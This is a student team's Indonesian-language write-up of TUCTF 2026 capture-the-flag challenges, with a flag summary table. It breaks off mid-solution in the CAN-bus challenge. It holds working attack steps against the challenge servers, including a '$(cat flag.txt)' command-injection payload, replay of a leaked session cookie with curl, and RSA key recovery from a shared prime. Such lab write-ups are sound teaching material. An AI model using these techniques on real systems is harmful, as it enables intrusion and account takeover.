# WU-TUCTF-2026
# Tjahaja Sinar Jaya Abadi Team

| Nama                          | NRP        |
| ----------------------------- | ---------- |
| Revalinda Bunga Nayla Laksono | 5027251011 |
| Dea Chrisna Butarbutar        | 5027251035 |
| Dian Hanna Simanjuntak        | 5027251116 |

# Ringkasan Flag

| No. | Nama Soal | Flag |
|:---:|---|---|
| 1 | Magic Star | `TUCTF{m@g1c_byt3s}` |
| 2 | Ordering | `TUCTF{wow_d0n1_yo3_l0V3_w1R3s@rk}` |
| 3 | Roast of the Month | `TUCTF{1d0r_want_C0ff33_anym0r3}` |
| 4 | SuperSync | `TUCTF{D0yousuppOrtr0b0t$}` |
| 5 | Twenty-One Questions | `TUCTF{Yik3s!_Y0u_F0und_m3!}` |
| 6 | Dangling Flags | `TUCTF{y@u_found_th3_d4ngling_c0mm1t}` |
| 7 | Faulty Archive | `TUCTF{W@tch_Out_f0r_Th3_Backup}` |
| 8 | Capture the Wrapped | `TUCTF{XJLAPTVNBKLEYLU}` |
| 9 | The Wheels on the (CAN)Bus | `TUCTF{th3_wh33l5_g0_r0und_and_r0und}` |
| 10 | Salt Shed | `TUCTF{s4lt_th3_r04ds_n0t_th3_st4ck_0a8d0283}` |
| 11 | Bootleg | `TUCTF{1f_u_h4d_7h3_ch4nc3_70_ch4ng3_ur_f473_w00dy4_1b8C1!ln}` |
| 12 | notplayingfair | `TUCTF{youreallydecryptedmycipher}` |
| 13 | Join The Discord | `TUCTF{s33_y0u_1n_th3_d1sc0rd}` |
| 14 | Welcome | `TUCTF{w3lc0m3_t0_tuctf_2026}` |
  
# Soal 1: Magic Star  
**Nama Soal: Magic Star**  
**Kategori: Forensics**

Deskripsi soal:

I got this weird file and I can't seem to open it. Can you help?

File yang diberikan: `your_did_it.jpg`

## Penyelesaian

### 1. Mencoba membuka file

File `your_did_it.jpg` tidak bisa dibuka sebagai gambar JPEG biasa. Hal ini mencurigakan karena ekstensi file mengklaim `.jpg`, tapi image viewer gagal merender isinya.

### 2. Mengecek tipe file

```bash
file your_did_it.jpg
```

```text
your_did_it.jpg: JPEG image data
```

Tool `file` masih mendeteksinya sebagai JPEG karena beberapa byte awal file memang menyerupai signature JPEG.

### 3. Memeriksa magic bytes

```bash
xxd -l 64 your_did_it.jpg
```

```text
00000000: ffd8 ffe0 0d0a 1a0a 0000 000d 4948 4452  ............IHDR
00000010: 0000 0480 0000 0288 0806 0000 0008 2b81  ..............+.
00000020: 0d00 0000 0173 5247 4200 aece 1ce9 0000  .....sRGB.......
00000030: 0004 6741 4d41 0000 b18f 0bfc 6105 0000  ..gAMA......a...
```

Di sinilah ketahuan ada yang janggal:

- 4 byte pertama file adalah `ff d8 ff e0`, yang merupakan signature **JPEG**.
- Tapi tepat setelah itu muncul string `IHDR`, `sRGB`, `gAMA` — ini adalah nama-nama **chunk PNG**, bukan struktur JPEG sama sekali.

Signature PNG yang asli seharusnya:

```text
89 50 4e 47 0d 0a 1a 0a   (.PNG....)
```

Sedangkan file ini punya:

```text
ff d8 ff e0 0d 0a 1a 0a
```

Perhatikan bahwa **4 byte terakhir** (`0d 0a 1a 0a`) sudah cocok dengan bagian signature PNG, hanya **4 byte pertama** yang ditimpa dengan `ff d8 ff e0` (awalan JPEG). Jadi file aslinya adalah **PNG** yang 4 byte magic number-nya sengaja diganti agar terbaca/terdeteksi sebagai JPEG.

### 4. Mengecek konten tersembunyi

```bash
binwalk your_did_it.jpg
```

```text
DECIMAL       HEXADECIMAL     DESCRIPTION
--------------------------------------------------------------------------------
91            0x5B            Zlib compressed data, compressed
```

Ini konsisten dengan struktur PNG, karena chunk `IDAT` pada PNG memang berisi data gambar yang dikompresi dengan zlib/DEFLATE.

### 5. Memperbaiki magic bytes

Karena file aslinya adalah PNG, 4 byte pertama perlu dikembalikan menjadi signature PNG yang benar (`89 50 4e 47`):

```bash
cp your_did_it.jpg fixed.png
printf '\x89PNG' | dd of=fixed.png bs=1 count=4 conv=notrunc
```

Verifikasi:

```bash
file fixed.png
```

```text
fixed.png: PNG image data, 1152 x 648, 8-bit/color RGBA, non-interlaced
```

File sekarang terbaca sebagai PNG yang valid.

### 6. Membuka gambar

```bash
xdg-open fixed.png
```

![](/documentations/flag-1.png)

```text
TUCTF{m@g1c_byt3s}
```

### Kesimpulan

Ini adalah kasus **file signature manipulation**: sebuah file PNG asli disamarkan dengan mengganti 4 byte magic number pertamanya menjadi signature JPEG (`ff d8 ff e0`), sehingga file tersebut terlihat seperti JPEG yang rusak/tidak bisa dibuka — padahal struktur sisanya (chunk `IHDR`, `sRGB`, `gAMA`, `IDAT`, dst.) tetap murni PNG.

Dengan membandingkan magic bytes file terhadap signature format yang dikenal, lalu mengembalikan 4 byte pertama menjadi `89 50 4e 47` (signature PNG), file bisa dibuka kembali secara normal dan flag langsung terlihat di gambarnya.

Pelajarannya: ekstensi file dan hasil deteksi otomatis tidak selalu bisa dipercaya — selalu periksa **magic bytes** di awal file untuk memastikan format sebenarnya, terutama saat sebuah file "tidak bisa dibuka" padahal ukurannya wajar dan ada isi yang bisa dianalisis dengan `strings`/`binwalk`.

## Flag
```text
TUCTF{m@g1c_byt3s}
```  

# Soal 2: Ordering
**Nama Soal: Ordering** <br>
**Kategori: Forensics**

Diberikan sebuah file PCAP yang berisi trafik jaringan. Tugasnya adalah menemukan flag yang tersembunyi di dalam file tersebut.

## Penyelesaian

### 1. Pemeriksaan Awal File PCAP
Pertama, buka file PCAP di Wireshark, lalu periksa gambaran umum trafik menggunakan:
Menu Statistics → Protocol Hierarchy untuk melihat protokol apa saja yang ada. Untuk mempersempit tampilan dan pemantauan, digunakan filter bar seperti, dns, http, icmp.

![](/documentations/ordering-1.png)

### 2. Ditemukan Hex Subdomain yang dapat Didecode

Hex Subdomain	ASCII (setelah decode)
54554354467b776f	TUCTF{wo
775f64306e315f79	w_d0n1_y
773152337340726b	w1R3s@rk
7d	}
6f335f6c3056335f	o3_l0V3_

### 3. Decode Hex dan Susun Ulang Urutan
Setiap subdomain adalah hex encoding dari potongan flag. Teknik ini merupakan DNS exfiltration / DNS tunneling, di mana data dikirim sebagai subdomain dari query DNS agar terlihat seperti trafik normal.

Decode masing-masing hex:

- 54554354467b776f → TUCTF{wo
- 775f64306e315f79 → w_d0n1_y
- 773152337340726b → w1R3s@rk
- 7d → }
- 6f335f6c3056335f → o3_l0V3_

Potongan-potongan tersebut kemudian disusun ulang sesuai urutan timenya. Maka, urutan yang benar adalah:

```text
TUCTF{wo + w_d0n1_y + o3_l0V3_ + w1R3s@rk + }
```

### 4. Gabungkan Potongan Flag
Gabungkan seluruh potongan sesuai urutan logis:

```text
TUCTF{wow_d0n1_yo3_l0V3_w1R3s@rk}
```

Dibaca: "wow d0n1_y o3 l0V3 w1R3s@rk" → "wow, don't you love wireshark",sesuai dengan tema soal Wireshark.

## Flag
```text
TUCTF{wow_d0n1_yo3_l0V3_w1R3s@rk}
```  
  
# Soal 3: Roast of the Month  
**Nama Soal: Roast of the Month**  
**Kategori: Web**

Deskripsi soal:

Welcome Coffee Lovers come see if we have anything you like.

https://roast-of-the-month.tuctf.com

## Penyelesaian

### 1. Melihat halaman utama

Membuka `https://roast-of-the-month.tuctf.com` menampilkan halaman landing sederhana bertema kedai kopi, dengan dua link navigasi:

```html
<a href="/recipes">Recipes</a> |
<a href="/uploads">Community Uploads</a>
```  
  
![](/documentations/flag-3-1.png)  

View source halaman ini tidak memberi petunjuk tambahan (tidak ada komentar HTML, tidak ada file JavaScript). Jadi lanjut menelusuri dua link yang tersedia.

### 2. Menelusuri `/uploads`

Halaman `/uploads` menampilkan bagian "Community Uploads" dengan sorotan:

```text
Featured Community Roast
Board Reserve Roast

Selected for staff evaluation during this month's tasting cycle.

Staff judging review: 7714
/review/7714
```

Dari sini terlihat ada resep bernama "Board Reserve Roast" yang disebut sedang dievaluasi staf, dengan tautan ke `/review/7714`.

### 3. Membuka `/review/7714`

Halaman ini menampilkan:

```text
Review 7714
Private judging review.

Recipe UUID: 9f4d8a7c-3333-6666-aaaa-333333333333
```
  
![](/documentations/flag-3-2.png)  

Halaman ini secara eksplisit berlabel "Private judging review", tapi tetap bisa diakses tanpa autentikasi apa pun — dan yang lebih penting, halaman ini membocorkan **UUID resep** yang seharusnya tidak publik:

```text
9f4d8a7c-3333-6666-aaaa-333333333333
```

UUID ini terlihat janggal: blok-bloknya berisi pola berulang yang sangat tidak acak (`3333`, `6666`, `aaaa`, `333333333333`), berbeda dari UUID v4 yang semestinya acak penuh. Ini jadi sinyal kuat bahwa UUID ini sengaja dibocorkan sebagai bagian dari soal, bukan hasil generate yang aman.

### 4. Mengakses recipe lewat UUID

Karena pola endpoint di situs ini memakai path `/recipe/<id>` untuk resep, UUID yang bocor tadi dicoba langsung:

```text
https://roast-of-the-month.tuctf.com/recipe/9f4d8a7c-3333-6666-aaaa-333333333333
```
  
![](/documentations/flag-3-3.png)  
Halaman ini berhasil diakses tanpa autentikasi atau otorisasi tambahan apa pun, dan menampilkan konten resep "Board Reserve Roast" beserta flag-nya langsung di halaman.

### Kesimpulan kerentanan

Ini adalah kasus klasik **IDOR (Insecure Direct Object Reference)**:

1. Resep privat ("Board Reserve Roast") memiliki UUID sebagai pengenalnya, dengan asumsi UUID tidak bisa ditebak sehingga aman dijadikan satu-satunya kontrol akses.
2. Namun, UUID tersebut bocor lewat halaman `/review/7714` yang sendirinya tidak membutuhkan autentikasi untuk diakses, meski berlabel "Private judging review".
3. Endpoint `/recipe/<uuid>` tidak melakukan pengecekan otorisasi apa pun — siapa pun yang mengetahui (atau menebak) UUID-nya bisa langsung mengakses resep privat tersebut, termasuk flag di dalamnya.

Pelajarannya: UUID saja tidak cukup sebagai mekanisme kontrol akses jika (a) UUID itu bisa bocor lewat halaman lain, dan (b) server tidak memverifikasi hak akses pengguna terhadap resource yang diminta.

## Flag
```text
TUCTF{1d0r_want_C0ff33_anym0r3}
```  
  
# Soal 4: SuperSync  
**Nama Soal: SuperSync**  
**Kategori: Web**

Deskripsi soal:

SuperSync keeps a conference running smoothly through a collection of support and management tools. See if their systems are as secure as they should be.

https://supersync.tuctf.com

## Penyelesaian

### 1. Melihat halaman utama

Membuka `https://supersync.tuctf.com` menampilkan portal konferensi "SuperSync" dengan jadwal acara, daftar pembicara, dan bagian "Community News". Salah satu item berita berjudul **"October Infrastructure Update"** (21 Oktober 2026) menyebutkan:

```text
Support tooling upgrades, request replay capabilities, and improved troubleshooting workflows.
```

Frasa **"request replay capabilities"** jadi petunjuk awal bahwa ada tool internal terkait "replay" yang layak digali lebih lanjut.

### 2. Menemukan direktori tersembunyi lewat `robots.txt`

Mengecek `https://supersync.tuctf.com/robots.txt` menunjukkan:

```text
User-agent: *
Disallow: /staff/

# legacy conference resources
```

Entri `Disallow: /staff/` justru membocorkan keberadaan direktori `/staff` yang seharusnya tidak diiklankan ke publik.

### 3. Membuka `/staff`

Halaman ini menampilkan daftar staf SuperSync. Dari empat nama yang ada (Jenny Perez, Marcus Bell, Sofia Ramirez, Kenji Watanabe), **hanya Jenny Perez** yang namanya berupa tautan aktif ke `/staff/jenny-perez`, sementara nama lain tidak bisa diakses melalui path serupa.

Profil Jenny Perez (Operations Engineer) menyebutkan detail penting:

```text
Recently completed migration of the support ticket replay platform.
```

Ini mengonfirmasi bahwa "replay platform" yang disebut di berita adalah tool yang dikerjakan Jenny.

### 4. Membaca `/news/october-update` secara lengkap

Artikel berita lengkap memberi detail lokasi tool-nya secara eksplisit:

```text
The console lives alongside our other internal support tools at /support/replay.
```

### 5. Mengakses `/support/replay`

Halaman ini adalah **Support Replay Console** yang menampilkan daftar tiket berisi *capture* request HTTP yang terekam untuk keperluan debugging:

| Ticket | Title | Reporter | Category |
|---|---|---|---|
| #4405 | Speaker upload issue | speaker_tnair | Speaker Portal |
| #4412 | Badge generation failure | attendee_services | Attendee Services |
| #4418 | Conference dashboard inaccessible | organizer_jane | Organizer Tools |
| #4421 | Schedule synchronization issue | sofia.ramirez | Schedule & Calendar |

Tiket **#4418** menonjol karena kategorinya **"Organizer Tools"** — area yang paling mungkin berisi fungsi privilese tinggi, dibanding tiket lain yang berkaitan dengan fitur-fitur biasa (upload, badge, kalender).

### 6. Membuka `/support/replay/ticket/4418`

Pada capture request di tiket ini, sebagian besar header sensitif seperti `Authorization` memang di-redact menjadi `[REDACTED]`. Namun, satu baris **tidak ikut diredact**:

```text
Cookie: summit_session=CONF-4bd8f7-29f1c8
```

Ini adalah **session cookie asli milik `organizer_jane`** yang bocor karena proses redaksi hanya menyasar header `Authorization`, bukan `Cookie`.

### 7. Melakukan session hijacking

Dengan cookie yang bocor tadi, sesi `organizer_jane` bisa langsung dipakai ulang ("replay") untuk mengakses dashboard organizer:

```bash
curl -s -H "Cookie: summit_session=CONF-4bd8f7-29f1c8" https://supersync.tuctf.com/organizer/dashboard
```
  
![](/documentations/flag-4.png)  

Request ini berhasil terautentikasi sebagai `organizer_jane` tanpa perlu login, dan flag tampil langsung di halaman dashboard tersebut.

### Kesimpulan kerentanan

Ini adalah rantai beberapa kerentanan sekaligus:

1. **Information disclosure** lewat `robots.txt` yang membocorkan direktori `/staff` yang seharusnya tersembunyi.
2. **Enumerasi tiket (IDOR)** pada `/support/replay/ticket/<id>` tanpa kontrol otorisasi — siapa pun bisa membuka tiket milik staf lain.
3. **Sensitive data exposure**: fitur redaksi pada fitur *request replay* hanya menutupi header `Authorization`, tapi lupa menutupi header `Cookie` yang sama-sama berisi kredensial sesi aktif.
4. **Session hijacking**: cookie sesi yang bocor bisa langsung dipakai ulang untuk mengimpersonasi `organizer_jane` tanpa perlu mengetahui password sama sekali.

Pelajarannya: redaksi data sensitif pada log/tiket debugging harus mencakup **semua** kredensial (termasuk cookie sesi, token, API key), bukan hanya header yang "terlihat jelas" seperti `Authorization`.

## Flag
```text
TUCTF{D0yousuppOrtr0b0t$}
```  

# Soal 5: Twenty-One Questions  
**Nama Soal: Twenty-One Questions**
**Kategori: Pwn**

Deskripsi soal:

A hacking group has infected our servers with ransomware that encrypted all of our important files. However, there appears to be a game of 21 questions attached that we believe can be used to find the key to unencrypt our servers. Can you find the flag that we need?

`nc chal.tuctf.com 30007`

## Penyelesaian

### 1. Koneksi awal

Menghubungkan ke server dengan `nc`:

```bash
nc chal.tuctf.com 30007
```

Server menyambut dengan permainan tebak-tebakan ala "20 Questions":

```text
Join me for a game of 21 Questions. Can you guess what I'm thinking of? Ask away!
Question 1/21 >
```

Setiap pertanyaan yang dikirim dibalas dengan `The answer to "<pertanyaan>" is Yes/No.`, lalu nomor pertanyaan bertambah. Setelah 21 pertanyaan habis tanpa menebak dengan benar, server menutup sesi dengan pesan `Out of questions. See you next time!` dan tidak ada flag yang keluar, apa pun tebakan terakhirnya (sempat dicoba menebak "X-ray scanner" di pertanyaan terakhir, tetap gagal).

Ini jadi tanda bahwa menang tebak-tebakan bukan jalur untuk mendapat flag — kemungkinan besar input pertanyaan itu sendiri yang diproses dengan cara yang tidak aman di sisi server.

### 2. Mencari celah di input

Karena setiap pertanyaan yang dikirim di-echo balik persis dalam jawaban server (`The answer to "<input>" is ...`), ini adalah kandidat kuat untuk **command injection**: kemungkinan server menjalankan string pertanyaan lewat shell (misalnya dengan `os.system`/`subprocess` memakai `shell=True`, atau dibungkus `eval`/`sh -c`) sebelum menampilkannya kembali.

Dicoba dua percobaan sebagai pertanyaan:

**Percobaan 1 — Server-Side Template Injection (SSTI):**

```text
Question 1/21 > {{7*7}}
```

Hasilnya:

```text
The answer to "{{7*7}}" is No.
```

Input ditampilkan apa adanya, berarti tidak ada template engine yang mengevaluasi `{{7*7}}` — jalur SSTI buntu.

**Percobaan 2 — Command substitution shell:**

```text
Question 2/21 > $(cat flag.txt)
```

Hasilnya:

```text
The answer to "VFVDVEZ7WWlrM3MhX1kwdV9GMHVuZF9tMyF9" is Yes.
```  
![alt text](documentations/flag-5.png)  

Bagian dalam tanda kutip **bukan** string `$(cat flag.txt)` yang dikirim, melainkan hasil eksekusinya. Ini membuktikan bahwa input pertanyaan memang dijalankan sebagai perintah shell sebelum di-echo balik: `$(cat flag.txt)` dieksekusi oleh shell, menghasilkan isi file `flag.txt`, dan hasil itulah yang ditampilkan (bukan teks pertanyaan asli).

### 3. Decode hasil

String yang muncul, `VFVDVEZ7WWlrM3MhX1kwdV9GMHVuZF9tMyF9`, terlihat seperti Base64 (isi `flag.txt` kemungkinan sudah di-encode base64 di server, atau memang begitu disimpan). Decode:

```bash
echo VFVDVEZ7WWlrM3MhX1kwdV9GMHVuZF9tMyF9 | base64 -d
```

Hasil decode:

```text
TUCTF{Yik3s!_Y0u_F0und_m3!}
```
  
![alt text](documentations/flag-5-1.png)  

### Ringkasan celah

- Permainan "21 Questions" hanyalah kedok; inputnya tidak pernah benar-benar dipakai untuk logika tebak-menebak melainkan diteruskan ke shell di server.
- `{{7*7}}` dipakai untuk menyingkirkan dugaan SSTI, dan terbukti tidak relevan.
- `$(cat flag.txt)` berhasil karena server menjalankan input lewat shell (command injection), sehingga isi `flag.txt` ikut terbaca dan ditampilkan balik ke client, dalam bentuk Base64.

## Flag
```text
TUCTF{Yik3s!_Y0u_F0und_m3!}
```  

# Soal 6: Dangling Flags
**Nama Soal: Dangling Flags** <br>
**Kategori: Forensic (Git Forensics)**

Seorang developer meninggalkan rahasia di dalam repositori Git. Rahasia tersebut memberikan kredit tak terbatas kepada pelanggan, sehingga kita bisa mengambil camilan sepuasnya. 

## Penyelesaian

### 1. Pastikan repositori Git tersedia dan Periksa riwayat Git

Cek struktur repositoti git dan cari objek dangling

```bash
ls 
git fsck --lost-found
```
![alt text](documentations/dagling-flag-1.png)

### 2. Cari objek dangling

Gunakan `git fsck` untuk mencari objek yang tidak terjangkau:

```bash
git fsck --unreachable --lost-found
```
![alt text](documentations/dagling-flag-2.png)

Objek `dangling blob` adalah isi file lama yang masih tersimpan. Objek `dangling commit` adalah commit lama yang sudah tidak direferensikan.

### 4. Baca isi objek dangling

```bash
git show <hash-commit>
```
![alt text](documentations/dagling-flag-3.png)


---

## Flag

Ambil Flag yang Sesuai

Format flag:

```text
TUCTF{y@u_found_th3_d4ngling_c0mm1t}
```

# Soal 7: Faulty Archive
**Nama Soal: Archive**  
**Kategori: Cryptography**

Diberikan empat file, yaitu `archive.b64`, `flag.enc`, `portal.log`, dan `public.pem`. Berdasarkan deskripsi soal, terdapat infrastruktur lama yang telah dinonaktifkan dan seluruh data sensitif seharusnya sudah dihapus sebelum proses pengarsipan. Tugasnya adalah menemukan informasi sensitif yang masih tertinggal dan menggunakannya untuk memperoleh flag.

![](/documentations/faulty-archive-1.png)

## Penyelesaian

### 1. Pemeriksaan Awal File

Pertama, dilakukan pemeriksaan terhadap seluruh file yang diberikan menggunakan perintah:

```bash
file *
ls -lah
```

Hasil pemeriksaan menunjukkan bahwa seluruh file merupakan teks ASCII dengan ukuran relatif kecil. Berikut file yang ditemukan:

- `archive.b64`
- `flag.enc`
- `portal.log`
- `public.pem`

Selanjutnya, dilakukan pemeriksaan terhadap file `portal.log` untuk mencari informasi yang mungkin tertinggal dari sistem lama.

### 2. Analisis File portal.log

File `portal.log` dibuka menggunakan perintah:

```bash
cat portal.log
```

Ditemukan beberapa informasi penting:

```text
[INFO] Backup service initialized
[INFO] Rotation policy loaded
[INFO] key-archive-01 purge complete
[INFO] key-archive-02 purge complete

[INFO] Audit exception granted for key-archive-03
```

Dari log tersebut, diketahui bahwa `key-archive-01` dan `key-archive-02` telah dihapus. Namun, terdapat pengecualian audit untuk `key-archive-03`, yang mengindikasikan bahwa masih ada informasi key lama yang dipertahankan.

Selain itu, ditemukan bagian berikut:

```text
[DEBUG] archival blob id=7b91
[DEBUG] payload=bj01OTAwMjI5MTQ1NTg0MzM2NDE3MzgxOTIxMTEyMzg3NTkxMzI3Mjk5NDE1NTI0NDE2NTE1NjIxNzk2MjA5Njc2MDY2MjMxOTY0MjQyNDczNDI5MzQwMTkzOTM5NjU1MjE0MTMyMjMxNTU2MTEyODc4MTk5MzY5NDE4NzgyMTk2NDk3NjgwMjY1NTE1NjQ4NDAxMDI5MjUxOTc2OTgyODg3ODA4NjcxMTkxNzI0MzA1NTM1ODgyODg1OTk4OTkzODMzMzA5MjEyOTMyNDcyNjMwNTg4NDkxMzE4ODU0Nzk0ODU5OTk3NzQ5MTU0MDg3Nzg0NjgzOTE3MTc0MDA4NzQ3NzcxMDcxMTkwMzIxMjQxMDIxODQ1ODkxMTAwOTk1MjQxODQ1NTcwMDIwNTcwNzg5NTQ5MQplPTY1NTM3Cg==
```

Payload tersebut merupakan data yang dienkode menggunakan Base64. Setelah didekode, diperoleh parameter RSA berupa:

- `n` = modulus RSA dari `key-archive-03`.
- `e` = 65537 (public exponent).

Informasi tersebut menjadi petunjuk awal untuk menganalisis mekanisme enkripsi yang digunakan.

### 3. Decode File archive.b64 dan Analisis JWT

Selanjutnya, file `archive.b64` diperiksa menggunakan perintah:

```bash
base64 -d archive.b64
```

![](/documentations/faulty-archive-2.png)

Hasil decoding menunjukkan bahwa file tersebut berisi JSON dengan sebuah `backup_token` berbentuk JSON Web Token (JWT).

Token tersebut memiliki informasi berikut:

| Field | Nilai |
|---|---|
| alg | RS256 |
| sub | backup_admin |
| role | service-account |
| kid | key-archive-03 |
| archive_location | portal.log |

Pada bagian comment juga ditemukan informasi:

```text
legacy public keys retained for audit purposes
```

Informasi tersebut memperkuat dugaan bahwa key lama masih tertinggal dalam arsip. Selain itu, algoritma RS256 menunjukkan bahwa sistem menggunakan RSA untuk proses penandatanganan token.

### 4. Analisis File public.pem dan flag.enc

Selanjutnya, file `public.pem` diperiksa menggunakan:

```bash
cat public.pem
```

Ditemukan dua parameter RSA:

- `n` = modulus RSA.
- `e` = 65537.

File tersebut ternyata menggunakan format teks sederhana berupa pasangan `n` dan `e`, bukan format PEM standar. Oleh karena itu, perintah:

```bash
openssl pkey -pubin -in public.pem -text -noout
```

tidak berhasil membaca file tersebut.

Kemudian, file `flag.enc` diperiksa:

```bash
cat flag.enc
```

![](/documentations/faulty-archive-3.png)

Isinya berupa bilangan bulat yang sangat besar. Bilangan tersebut merupakan ciphertext RSA, bukan teks biasa maupun data Base64.

### 5. Menemukan Shared Prime Factor pada RSA

Setelah memperoleh dua modulus RSA, yaitu modulus dari `portal.log` dan modulus dari `public.pem`, dilakukan analisis untuk mengetahui apakah keduanya memiliki faktor prima yang sama.

Dalam RSA, modulus dibentuk dari perkalian dua bilangan prima:

\[
n=p\times q
\]

Apabila dua modulus menggunakan faktor prima yang sama, faktor tersebut dapat ditemukan menggunakan algoritma Greatest Common Divisor (GCD):

\[
p=\gcd(n_1,n_2)
\]

Dengan menggunakan Python:

```python
import math

p = math.gcd(n1, n2)

print(p)
```

Diperoleh faktor prima yang sama:

```text
7114291217692627183663138437620956091280091788180742039954391655981473724260011466481939082632908776127032741066501153271468645302613773358750626259479741
```

Temuan ini menunjukkan adanya kelemahan pada implementasi RSA karena kedua modulus menggunakan faktor prima yang sama.

### 6. Rekonstruksi Private Key dan Dekripsi Ciphertext

Setelah memperoleh faktor prima bersama, modulus RSA dari `public.pem` dapat difaktorkan untuk mendapatkan faktor prima lainnya.

Persamaannya:

\[
q=\frac{n_2}{p}
\]

Kemudian, dihitung nilai Euler's Totient:

\[
\phi(n)=(p-1)(q-1)
\]

Selanjutnya, private exponent diperoleh menggunakan invers modular:

\[
d=e^{-1}\bmod \phi(n)
\]

Setelah nilai private exponent ditemukan, ciphertext pada `flag.enc` dapat didekripsi menggunakan operasi RSA:

\[
m=c^d\bmod n_2
\]

Proses tersebut dilakukan menggunakan Python:

```python
import math

# Mencari faktor prima yang sama
p = math.gcd(n1, n2)

# Mendapatkan faktor prima kedua
q = n2 // p

# Menghitung totient
phi = (p - 1) * (q - 1)

# Menghitung private exponent
d = pow(65537, -1, phi)

# Dekripsi ciphertext
m = pow(c, d, n2)

# Mengubah hasil dekripsi menjadi teks
flag = m.to_bytes((m.bit_length() + 7) // 8, "big")

print(flag.decode())
```

Hasil dekripsi menghasilkan teks yang dapat dibaca dan merupakan flag dari challenge.

![](/documentations/faulty-archive-flag.png)

## Flag

```text
TUCTF{W@tch_Out_f0r_Th3_Backup}
```

# Soal 8: Capture the Wrapped
**Nama Soal: Capture the Wrapped** <br>
**Kategori: Forensics**

Diberikan sebuah website yang menampilkan halaman musik bergaya *Wrapped*. Tugasnya adalah melakukan analisis terhadap website dan file audio yang digunakan untuk menemukan flag tersembunyi.

## Penyelesaian

### 1. Pemeriksaan Awal Website

Pertama, buka website challenge melalui browser. Pada halaman awal ditemukan tampilan seperti rangkuman musik tahunan yang berisi informasi pengguna, lagu, artis, dan genre musik.

![](/documentations/wrapped-1.png)

Selanjutnya, lakukan pemeriksaan terhadap source code halaman menggunakan fitur **View Page Source**. Pada HTML ditemukan sebuah komentar yang berisi teks menyerupai flag:

```text
TUCTF{n1c3_try_but_th1s_1s_n0t_1t}
```
![](/documentations/wrapped-2.png)

Namun, komentar tersebut merupakan flag palsu (*decoy flag*), sesuai petunjuk yang terdapat pada isi komentar.

### 2. Analisis JavaScript Website

Selanjutnya, periksa file JavaScript yang digunakan oleh website, yaitu `app.js`, melalui Developer Tools pada browser.

File tersebut dapat diperiksa menggunakan Console dengan perintah:

```javascript
fetch('/app.js')
  .then(response => response.text())
  .then(data => console.log(data));
```

Dari hasil pemeriksaan, ditemukan objek `DATA` yang berisi informasi musik pengguna, termasuk daftar lagu dan lokasi file audio.

Terdapat lima file audio yang digunakan oleh website, yaitu:

- `audio/t1.mp3`
- `audio/t2.mp3`
- `audio/t3.mp3`
- `audio/t4.mp3`
- `audio/t5.mp3`

### 3. Mengunduh dan Memeriksa File Audio

Kelima file audio kemudian diunduh menggunakan Kali Linux untuk dilakukan analisis lebih lanjut.

```bash
mkdir -p ~/TUCTF/wrapped/audio
cd ~/TUCTF/wrapped/audio

for i in 1 2 3 4 5; do
    wget "https://capture-the-wrapped.tuctf.com/audio/t${i}.mp3"
done
```

Pertama, periksa tipe file menggunakan perintah:

```bash
file *.mp3
```

Hasil pemeriksaan menunjukkan bahwa seluruh file merupakan audio berformat MP3.

Selanjutnya, periksa metadata setiap file menggunakan ExifTool:

```bash
exiftool *.mp3
```

Tidak ditemukan metadata yang secara langsung menunjukkan keberadaan flag tersembunyi.

Pemeriksaan teks menggunakan `strings` juga dilakukan:

```bash
for f in *.mp3; do
    echo "===== $f ====="
    strings -a "$f" | grep -iE 'TUCTF|flag|secret'
done
```

Hasilnya tidak menunjukkan adanya teks flag yang dapat ditemukan secara langsung di dalam file audio.

### 4. Analisis Spectrogram Audio

Karena pemeriksaan metadata dan teks belum menemukan flag, selanjutnya dilakukan analisis visual menggunakan **spectrogram**.

Spectrogram digunakan untuk menampilkan distribusi frekuensi suara terhadap waktu sehingga pola atau tulisan tersembunyi pada audio dapat terlihat.

![](/documentations/wrapped-3.png)

Pembuatan spectrogram dilakukan menggunakan FFmpeg. Sebagai contoh, untuk file `t3.mp3` digunakan perintah:

```bash
ffmpeg -y -i t3.mp3 \
-lavfi "showspectrumpic=s=1600x900:legend=1" \
t3-spec.png
```

![](/documentations/wrapped-4.png)

Setelah gambar spectrogram dibuka, ditemukan bagian yang mencurigakan pada frekuensi tinggi, sekitar 19–21 kHz dan rentang waktu sekitar detik ke-43 hingga ke-64.

Bagian tersebut memiliki pola visual yang berbeda dari frekuensi audio lainnya sehingga perlu diperiksa lebih lanjut.

### 5. Memisahkan Bagian Audio yang Mencurigakan

Untuk memperjelas pola yang ditemukan, bagian audio pada `t3.mp3` dipotong mulai dari detik ke-42 selama 22 detik.

```bash
ffmpeg -y -ss 42 -t 22 -i t3.mp3 \
-vn -ac 1 -ar 44100 t3-segment.wav
```
![](/documentations/wrapped-5.png)

Hasil pemotongan audio kemudian dibuat menjadi spectrogram kembali:

```bash
ffmpeg -y -i t3-segment.wav \
-lavfi "showspectrumpic=s=1600x900:legend=1" \
t3-segment-spec.png
```
![](/documentations/wrapped-flag.png)

Gambar spectrogram hasil pemotongan menunjukkan tulisan yang tersembunyi dengan jelas pada bagian frekuensi tinggi.

Dari hasil analisis visual tersebut, ditemukan teks:

```text
TUCTF{XJLAPTVNBKLEYLU}
```

## Flag

Flag berhasil ditemukan melalui analisis spectrogram pada file audio `t3.mp3`.

```text
TUCTF{XJLAPTVNBKLEYLU}
```

# Soal 9: The Wheels on the (CAN) Bus
**Nama Soal: The Wheels on the (CAN) Bus** <br>
**Kategori: CAR**

Diberikan akses ke sebuah *test bench* kendaraan melalui:

```bash
nc chal.tuctf.com 30004
```

Kendaraan memiliki CAN bus yang terhubung ke terminal. Kita dapat mengirim frame CAN, mendengarkan lalu lintas bus, dan mengatur frame periodik. Petunjuk soal menyebutkan “lost connection to the wheels” dan “talk to each other over a CAN”, sehingga fokus analisis adalah komunikasi diagnostik kendaraan melalui CAN.

Tujuan: menemukan flag yang tersimpan di salah satu ECU kendaraan.

![alt text](documentations/CAN-bus-1.png)

---

## Penyelesaian

### 1. Identifikasi Protokol

Terminal menampilkan frame CAN dengan format:

```text
(timestamp) ID [length] data
```

ID diagnostik standar kendaraan biasanya:

- `7E0`–`7E7`: request dari tester ke ECU
- `7E8`–`7EF`: response dari ECU

Protokol diagnostik yang digunakan adalah **UDS (ISO 14229)** di atas **ISO-TP (ISO 15765-2)**.

Service UDS yang relevan untuk membaca data adalah:

```text
0x22 = ReadDataByIdentifier
```

Format request:

```text
7E0#03 22 F1 90
```

Keterangan:

- `03` = panjang payload UDS pada Single Frame ISO-TP
- `22` = service ReadDataByIdentifier
- `F1 90` = Data Identifier (DID)

### 2. Mencoba DID Umum

Pertama, coba DID standar `F190` (VIN) ke ECU `7E0`:

```text
listen 7E8
send 7E0#0322F190
